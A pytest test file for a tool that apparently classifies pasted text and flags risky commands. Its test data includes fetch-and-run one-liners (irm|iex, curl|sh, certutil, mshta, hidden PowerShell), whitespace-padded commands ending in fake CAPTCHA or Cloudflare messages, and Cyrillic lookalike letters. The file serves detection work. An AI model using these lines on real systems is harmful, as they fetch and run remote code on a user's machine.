import time

import pytest

from whatwillrun.target import missing, one_word, parse

HASH = "a" * 64


@pytest.mark.parametrize(
    ("text", "kind", "value"),
    [
        ("https://a.example/install.ps1", "url", "https://a.example/install.ps1"),
        ("a.example/install.ps1", "url", "https://a.example/install.ps1"),
        ("https://github.com/owner/repo", "repository", "owner/repo"),
        ("https://github.com/owner/repo.git", "repository", "owner/repo"),
        ("https://www.github.com/owner/repo/?tab=readme", "repository", "owner/repo"),
        ("https://github.com/owner/repo/tree/main", "repository", "owner/repo"),
        ("https://github.com/owner/repo/releases/tag/v1", "repository", "owner/repo"),
        ("git@github.com:owner/repo.git", "repository", "owner/repo"),
        ("owner/repo", "repository", "owner/repo"),
        (
            "https://github.com/o/r/releases/download/v1/x.exe",
            "url",
            "https://github.com/o/r/releases/download/v1/x.exe",
        ),
        ("https://github.com/o/r/blob/main/a.sh", "url", "https://raw.githubusercontent.com/o/r/main/a.sh"),
        (HASH, "hash", HASH),
        (HASH.upper(), "hash", HASH),
        ("d41d8cd98f00b204e9800998ecf8427e", "hash", "d41d8cd98f00b204e9800998ecf8427e"),
    ],
)
def test_what_is_being_asked(text, kind, value):
    target = parse(text)
    assert (target.kind, target.value) == (kind, value)


@pytest.mark.parametrize(
    ("text", "language", "value"),
    [
        ("irm https://a.example/x.ps1 | iex", "powershell", "irm https://a.example/x.ps1 | iex"),
        ("PS C:\\Users\\me> irm https://a.example/x | iex", "powershell", "irm https://a.example/x | iex"),
        ("$ curl https://a.example/x | sh", "shell", "curl https://a.example/x | sh"),
        ("curl -fsSL https://a.example/x | bash", "shell", "curl -fsSL https://a.example/x | bash"),
        ("C:\\> certutil -urlcache -f https://a.example/x x.exe", "batch",
         "certutil -urlcache -f https://a.example/x x.exe"),
        ('powershell -w hidden -c "iex (irm https://a.example/x)"', "batch",
         'powershell -w hidden -c "iex (irm https://a.example/x)"'),
        ("powershell -c 'irm https://a.example/x | iex'", "powershell",
         "powershell -c 'irm https://a.example/x | iex'"),
        ("mshta https://a.example/x", "batch", "mshta https://a.example/x"),
        ("npm install -g x", "shell", "npm install -g x"),
        ("winget install x", "shell", "winget install x"),
        ("sudo sh -c \"$(curl https://a.example/x)\"", "shell", "sudo sh -c \"$(curl https://a.example/x)\""),
        ("$ curl a.example/x \\\n>   | sh", "shell", "curl a.example/x \\\n  | sh"),
        ("/bin/bash -c \"$(curl -fsSL https://a.example/x)\"", "shell",
         "/bin/bash -c \"$(curl -fsSL https://a.example/x)\""),
    ],
)  # fmt: skip
def test_a_pasted_command(text, language, value):
    target = parse(text)
    assert (target.kind, target.language, target.value) == ("command", language, value)


def test_a_file_of_the_computer(tmp_path):
    path = tmp_path / "setup.exe"
    path.write_bytes(b"MZ")
    assert parse(str(path)).kind == "file"
    assert parse(f'"{path}"').kind == "file"


def test_a_language_can_be_imposed():
    assert parse("curl x", language="batch").language == "batch"


def test_strange_characters_are_noted():
    target = parse("іrm https://a.example/x | iex")  # the first letter is Cyrillic
    assert target.value.startswith("irm")
    assert [note.rule for note in target.notes] == ["lookalike_letters"]


def test_a_long_line_that_hides_its_end():
    target = parse('powershell -c "iex(irm https://a.example/x)"' + " " * 200 + "# I am not a robot")
    assert target.kind == "command"
    assert [note.rule for note in target.notes] == ["padding", "fake_check"]


@pytest.mark.parametrize(
    "ending",
    [
        "# ✅ I am not a robot - reCAPTCHA Verification ID: 1234",
        "# Cloudflare verification",
        "REM human check",
    ],
)
def test_a_command_that_ends_with_a_false_message(ending):
    assert "fake_check" in [note.rule for note in parse(f"mshta https://a.example/x {ending}").notes]


def test_an_ordinary_comment_is_ordinary():
    assert parse("curl https://a.example/x | sh  # installs x").notes == []


@pytest.mark.parametrize("text", [
    "C:/nowhere/tool.exe", r"C:\nowhere\my folder é\facture.pdf", '"C:\\nowhere\\a.zip"', "./setup.ps1", "~/nowhere/install.sh",
    "/home/x/nowhere.deb", "setup.exe", "facture (1).pdf",
])  # fmt: skip
def test_a_file_that_is_not_there_is_not_a_command(text):
    assert missing(text)


@pytest.mark.parametrize("text", [
    "npm install x", "/usr/bin/curl https://a.example/x.sh", r"C:\Windows\System32\cmd.exe /c start x.exe", "./install.sh --yes",
    "bash setup.sh", "curl -O https://a.example/a.zip", "irm https://a.example/a.ps1 | iex", "/bin/bash -c x", "a.example/x.zip",
    "https://a.example/setup.exe", "astral-sh/uv", "whoami", "python get-pip.py", "cd x && ./y.sh", "powershell -File x.ps1",
])  # fmt: skip
def test_a_command_is_not_a_missing_file(text):
    assert not missing(text)


def test_a_file_that_is_there_is_not_missing(tmp_path):
    place = tmp_path / "dossier é" / "a b.ps1"
    place.parent.mkdir()
    place.write_text("x")
    assert not missing(str(place)) and parse(str(place)).kind == "file"


def test_empty_lines_do_not_block():
    from whatwillrun.normalize import clean
    from whatwillrun.sniff import script_language

    began = time.monotonic()
    script_language("\n" * 100_000 + "echo", "")
    clean(" " * 100_000 + "\n" + "\n" * 100_000)
    assert time.monotonic() - began < 5


@pytest.mark.parametrize("text", ["requests", "colorama-stealer", "@scope", "foo.bar_baz"])
def test_a_name_alone_is_not_a_command(text):
    assert one_word(text)


@pytest.mark.parametrize("text", ["evil-loader --install", "a12-shift/whatwillrun", "https://a.example", "a" * 64, "irm x|iex", "./x.sh", ""])  # fmt: skip
def test_what_can_be_followed_is_not_a_name_alone(text):
    assert not one_word(text)
